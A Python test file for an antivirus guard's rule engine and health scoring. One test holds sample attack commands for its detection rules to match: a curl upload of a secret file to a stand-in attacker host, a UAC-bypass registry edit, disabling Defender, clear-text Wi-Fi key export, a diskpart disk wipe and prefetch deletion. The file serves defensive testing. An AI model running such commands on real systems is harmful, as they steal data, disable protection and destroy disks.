from __future__ import annotations

import re
from pathlib import Path

from dreamav.guard.health import evaluate_guard_health
from dreamav.guard.rules import COMMAND_RULES, REG_TARGETS, RuleSet


def _ruleset(tmp_path: Path) -> RuleSet:
    return RuleSet(tmp_path / "rules.json", tmp_path, tmp_path)


def test_builtin_rules_audit_clean_and_counts(tmp_path: Path) -> None:
    rules = _ruleset(tmp_path)
    audit = rules.audit()
    assert audit["score"] == 100
    assert audit["grade"] == "excellent"
    assert audit["grade_label"] == "优秀"
    stats = audit["stats"]
    assert stats["total"] == stats["enabled"]
    assert stats["total"] >= 228
    assert stats["disabled"] == 0
    assert stats["critical_disabled"] == 0
    assert audit["findings"] and audit["findings"][0]["level"] == "ok"

    # 命令规则与注册表监控目标数量符合本轮增强后的基线，且 id 唯一
    assert len(COMMAND_RULES) == 139
    assert len({item.id for item in COMMAND_RULES}) == 139
    assert len(REG_TARGETS) == 85
    assert len({item.id for item in REG_TARGETS}) == 85


def test_new_command_rules_match_expected_attack_samples() -> None:
    pattern_by_id = {rule.id: rule.pattern for rule in COMMAND_RULES}
    samples = {
        "cmd.wscript_unc": r"wscript.exe \\evil\share\run.vbs",
        "cmd.ps_new_service": r'powershell -Command New-Service -Name TestSvc -BinaryPathName "%APPDATA%\evil.exe"',
        "cmd.ps_register_scheduled_task": r'powershell Register-ScheduledTask -TaskName X -Action (New-ScheduledTaskAction -Execute "$env:APPDATA\a.exe") -Hidden',
        "cmd.pnputil_add_driver": r"pnputil /add-driver %TEMP%\evil.inf /install",
        "cmd.dism_disable_defender": r"Dism /Online /Disable-Feature /FeatureName:Windows-Defender",
        "cmd.wlan_key_export": r"netsh wlan show profile name=Home key=clear",
        "cmd.curl_upload": r"curl.exe -F file=@C:\Users\me\secret.zip https://evil.example/up",
        "cmd.reg_import_temp": r"reg import %TEMP%\evil.reg",
        "cmd.forensic_clean": r"del /f C:\Windows\Prefetch\*.pf",
        "cmd.uac_bypass_registry": r"reg add HKCU\Software\Classes\ms-settings\shell\open\command /ve /d cmd.exe",
        "cmd.diskpart_inline_wipe": r'cmd /c "echo select disk 0 && echo clean | diskpart"',
        "cmd.bootrec_repair": r"bootrec /fixmbr",
        "cmd.bcdboot_rewrite": r"bcdboot C:\Windows /s S: /f UEFI",
    }
    for rule_id, text in samples.items():
        assert rule_id in pattern_by_id, rule_id
        assert re.search(pattern_by_id[rule_id], text, re.IGNORECASE), f"{rule_id} 未命中样例：{text}"


def test_audit_flags_broad_allow_disabled_critical_and_hits(tmp_path: Path) -> None:
    rules = _ruleset(tmp_path)
    broad, error = rules.add_rule("信任整个 C 盘", "file", r"C:\*", "allow", severity="low")
    assert broad is not None and not error
    ok, message = rules.set_enabled("reg.ae_debug", False)
    assert ok, message
    rules.record_command_hit("cmd.curl_upload")
    rules.record_command_hit("cmd.curl_upload")

    audit = rules.audit()
    assert audit["score"] < 100
    assert audit["stats"]["critical_disabled"] == 1
    assert audit["stats"]["broad_allow"] >= 1
    titles = [item["title"] for item in audit["findings"]]
    assert any("过宽" in title for title in titles)
    assert any("严重" in title for title in titles)
    levels = {item["level"] for item in audit["findings"]}
    assert "risk" in levels

    builtin = {rule.id: rule for rule in rules.builtin_rules()}
    assert builtin["cmd.curl_upload"].hits == 2
    assert builtin["cmd.curl_upload"].last_hit > 0
    assert builtin["reg.ae_debug"].enabled is False


def test_evaluate_guard_health_good_and_problem_payloads(tmp_path: Path) -> None:
    audit = _ruleset(tmp_path).audit()
    good_payload = {
        "running": True, "starting": False, "stopping": False, "retry_stop": False,
        "mode": "protect", "defense_backend": "wesp", "defense_preset": "balanced",
        "defense_backend_effective": "wesp", "admin": {"elevated": True},
        "memory": {"enabled": True, "sensitivity": "medium"},
        "decoys": {"enabled": True, "count": 8},
    }
    good = evaluate_guard_health(good_payload, audit)
    assert good["score"] == 100
    assert good["grade"] == "excellent"
    assert good["attention"] == 0
    assert all(item["level"] == "ok" for item in good["checks"])
    assert {item["id"] for item in good["checks"]} >= {
        "guard_state", "admin", "backend", "mode", "memory", "decoys", "rules"}

    bad_audit = {
        "score": 60, "grade_label": "需关注", "summary": "存在 1 条过宽的信任规则。",
        "findings": [{"level": "risk", "title": "存在过宽的信任规则",
                      "hint": "缩小规则匹配范围或停用该规则。"}],
    }
    bad_payload = {
        "running": False, "mode": "monitor", "defense_backend": "r0",
        "defense_preset": "monitor", "defense_backend_effective": "none",
        "admin": {"elevated": False, "note": "当前不是管理员"},
        "r0": {"available": False, "error": "未检测到驱动"},
    }
    bad = evaluate_guard_health(bad_payload, bad_audit)
    assert bad["score"] < 75
    assert bad["grade"] in ("attention", "risk")
    assert bad["attention"] >= 4
    assert "需要关注" in bad["summary"]
    levels = {item["id"]: item["level"] for item in bad["checks"]}
    assert levels["guard_state"] == "warn"
    assert levels["admin"] == "warn"
    assert levels["backend"] == "warn"
    assert levels["rules"] == "fail"


def test_evaluate_guard_health_handles_starting_and_missing_audit() -> None:
    starting = evaluate_guard_health({"starting": True, "admin": {"elevated": True},
                                      "defense_backend": "wesp"}, None)
    levels = {item["id"]: item["level"] for item in starting["checks"]}
    assert levels["guard_state"] == "info"
    assert all(item["id"] != "rules" for item in starting["checks"])